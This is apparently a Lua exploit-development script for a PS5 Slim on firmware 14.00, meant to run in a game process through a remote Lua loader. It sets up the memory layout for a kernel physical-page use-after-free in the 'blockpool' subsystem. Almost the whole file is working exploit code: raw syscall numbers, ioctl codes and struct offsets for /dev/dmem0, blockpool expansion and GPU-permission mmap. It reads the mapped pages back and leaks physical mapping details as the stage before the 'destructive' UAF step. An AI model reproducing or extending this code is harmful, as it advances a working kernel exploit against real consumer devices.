-- F1 blockpool bring-up from the game process (remote_lua_loader, PS5 Slim 14.00).
--
-- F1 = the only MAGAZINE-FREE victim in the audit (physical-page UAF via the blockpool
-- mapping-split bug). From WebKit every gate opened EXCEPT the final mmap(0x33), which hit
-- ENOMEM/EPERM due to DMEM/GPU-VM budget scarcity in the WebCore sandbox. The game process
-- has real GPU-VM budget -> this is the make-or-break re-test.
--
-- Pipeline (all gates individually console-proven in galberik bp_bringup.js):
--   open /dev/dmem0 -> DMEM allocate 2MiB (0xc0288011) -> blockpool_open(0)
--   -> expand the pool (0xc020a801) -> query free blocks (0x4010a802)
--   -> mmap(0, 2MiB, PROT 0x33, MAP_SHARED, bp_fd, 0)   <-- the wall; canonical base == F1 LIVE
--   -> read back page[0] (safe: a successful blockpool mmap is backed) -> virtual_query(base)
--
-- NON-DESTRUCTIVE: alloc/map are process-local + reversible; does NOT perform the split/unmap
-- UAF (that is the next, destructive step). A read fault would hit the loader signal handler, not panic.
--
-- Run: python3 send_lua.py 192.168.48.93 9026 bp_bringup.lua

syscall.resolve({
  getpid = 20, open = 5, close = 6, ioctl = 0x36, mmap = 0x1dd,
  blockpool_open = 0x28d, virtual_query = 0x23c,
})

local O_RDWR, O_NONBLOCK, MAP_SHARED = 2, 4, 1
local PROT_33 = 0x33                       -- CPU R/W (0x3) + GPU R/W (0x30); mandatory for blockpool fo_mmap
local DMEM_ALLOC_MAIN = 0xc0288011
local BP_EXPAND       = 0xc020a801
local BP_QUERY        = 0x4010a802
local N        = 0x200000                  -- 2 MiB
local GPUVA_HI = 0x5000000000

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function cstr(s)
  local p = memory.alloc(#s + 1)
  for i = 1, #s do memory.write_byte(p + i - 1, s:byte(i)) end
  memory.write_byte(p + #s, 0)
  return p
end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end
local function hexq(v) return string.format("0x%x", v) end

function main()
  print("[BP] bring-up  pid=" .. num(syscall.getpid()) .. "  fw=" .. tostring(FW_VERSION))

  local dfd = num(syscall.open(cstr("/dev/dmem0"), O_RDWR + O_NONBLOCK, 0))
  if not (dfd >= 0 and dfd < 0x10000) then
    print("[BP] open(/dev/dmem0) FAILED fd=" .. dfd .. " err=" .. errstr()); return
  end

  -- DMEM allocate struct (0x28): +0x08 searchEnd, +0x10 len, +0x18 align, +0x20 memoryType; +0x00 = physOut
  local ab = memory.alloc(0x28); zero(ab, 0x28)
  memory.write_qword(ab + 0x08, GPUVA_HI)
  memory.write_qword(ab + 0x10, N)
  memory.write_qword(ab + 0x18, N)
  memory.write_dword(ab + 0x20, 0)
  local ar = num(syscall.ioctl(dfd, DMEM_ALLOC_MAIN, ab))
  local phys = num(memory.read_qword(ab + 0x00))
  print("[BP] dmem_fd=" .. dfd .. " alloc_ret=" .. ar .. " phys=" .. hexq(phys) .. " err=" .. errstr())

  local bfd = num(syscall.blockpool_open(0))
  if not (bfd >= 0 and bfd < 0x10000) then
    print("[BP] blockpool_open FAILED ret=" .. bfd .. " err=" .. errstr()); return
  end

  -- expand struct (0x20): +0x00 size (free += size>>16), +0x10 gpuva_hi window
  local xp = memory.alloc(0x20); zero(xp, 0x20)
  memory.write_qword(xp + 0x00, N)
  memory.write_qword(xp + 0x10, GPUVA_HI)
  local er = num(syscall.ioctl(bfd, BP_EXPAND, xp))

  local qb = memory.alloc(0x10); zero(qb, 0x10)
  local qr = num(syscall.ioctl(bfd, BP_QUERY, qb))
  local free_blocks = num(memory.read_dword(qb + 0x0)) + num(memory.read_dword(qb + 0x4))
  print("[BP] bp_fd=" .. bfd .. " expand_ret=" .. er .. " query_ret=" .. qr ..
        " free_blocks=" .. free_blocks .. " err=" .. errstr())

  -- THE WALL: blockpool mmap with prot 0x33.
  local base = num(syscall.mmap(0, N, PROT_33, MAP_SHARED, bfd, 0))
  print("[BP] mmap_base=" .. hexq(base) .. " err=" .. errstr())
  local canonical = base ~= 0 and base > 0 and base < 0x800000000000
  if not canonical then
    print("[BP] VERDICT: mmap FAILED (base=" .. hexq(base) .. ") — F1 still budget-walled here; expand_ret=" ..
          er .. " free=" .. free_blocks)
    return
  end

  -- backed page -> CPU-readable. (A fault lands in the loader signal handler, not a panic.)
  local q0 = num(memory.read_qword(base))
  local q1 = num(memory.read_qword(base + 8))
  print("[BP] page[0]=" .. hexq(q0) .. " page[8]=" .. hexq(q1))

  -- virtual_query(base): disclose the mapping's phys/offset (the surviving linchpin half; WebKit was EINVAL)
  local info = memory.alloc(0x100); zero(info, 0x100)
  local vr = num(syscall.virtual_query(base, 0, info, 0x100))
  local dump = ""
  for i = 0, 0x3f, 8 do dump = dump .. hexq(num(memory.read_qword(info + i))) .. " " end
  print("[VQ] virtual_query(base) ret=" .. vr .. " info[0x00..0x40]= " .. dump)

  print("[BP] VERDICT: F1 SUBSTRATE LIVE in game process — DMEM->blockpool->mmap(0x33) base=" ..
        hexq(base) .. " CPU-readable. Next: writability + split/unmap UAF.")
end

main()
